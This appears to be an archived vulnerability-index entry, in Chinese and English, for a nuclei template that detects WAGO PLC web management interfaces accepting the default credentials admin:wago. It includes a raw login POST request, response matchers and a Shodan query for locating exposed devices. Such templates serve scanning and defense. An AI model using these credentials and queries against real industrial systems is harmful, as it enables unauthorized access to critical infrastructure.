---
title: 'wago-webbased-default-login: WAGO Web based Management - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: WAGO Web based Management
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wago/wago-webbased-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Ioo4WSmR-L-dzYtqEyUdBUvNjhzeehCWKEe7h6nr-44QebLXhr3n5jktji-rQPWtCbyxJwCc8x4_61OXfNahWeri3Sep3jT4y8iCRvntznLJMPvZgw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wago/wago-webbased-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wago-web-based-management-default-login_27110
- https://www.wago.community/t/change-password-on-web-server-issue/1978
- https://www.wago.community/t/can-create-new-username-other-than-admin-to-access-wago-screen-touch-panel/898
- https://www.wago.community/t/wp400-762-3403-password/1955
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wago/wago-webbased-default-login.yaml
---

# wago-webbased-default-login: WAGO Web based Management - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ioo4WSmR-L-dzYtqEyUdBUvNjhzeehCWKEe7h6nr-44QebLXhr3n5jktji-rQPWtCbyxJwCc8x4_61OXfNahWeri3Sep3jT4y8iCRvntznLJMPvZgw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WAGO Web based Management
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Identified WAGO Web-Based Management interfaces that were accessible using default credentials (admin:wago).These interfaces are used to configure and monitor WAGO programmable logic controllers (PLCs) and automation systems. Use of factory-default credentials exposed critical OT infrastructure to unauthorized access.

## PoC

```yaml
id: wago-webbased-default-login

info:
  name: WAGO Web based Management - Default Login
  author: biero-el-corridor
  severity: high
  description: |
      Identified WAGO Web-Based Management interfaces that were accessible using default credentials (admin:wago).These interfaces are used to configure and monitor WAGO programmable logic controllers (PLCs) and automation systems. Use of factory-default credentials exposed critical OT infrastructure to unauthorized access.
  metadata:
    shodan-query: html:"WAGO Ethernet Web-based Management"
    verified: true
    max-request: 1
  tags: wago,default-login,vuln

http:
  - raw:
      - |
        POST /wbm/login.php HTTP/1.1
        Host: {{Hostname}}
        X-Requested-With: XMLHttpRequest
        Origin: {{RootURL}}
        Referer: {{RootURL}}/wbm/index.php

        {"username":"admin","password":"wago"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"username":"admin"'
          - '"isDefaultPW":"1"'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008825c486a7206189c3e03062def4591d485c3304a176e76b2007bff8c947474c02206895edc221dafa76c0f4f924bfa1cca93d70149bdcf8147c772b53e61ddef096:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wago-webbased-default-login-wago-web-based-management-default-login.yaml`](../../pocs/2025/2025_wago-webbased-default-login-wago-web-based-management-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wago/wago-webbased-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wago-web-based-management-default-login_27110
- https://www.wago.community/t/change-password-on-web-server-issue/1978
- https://www.wago.community/t/can-create-new-username-other-than-admin-to-access-wago-screen-touch-panel/898
- https://www.wago.community/t/wp400-762-3403-password/1955
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wago/wago-webbased-default-login.yaml
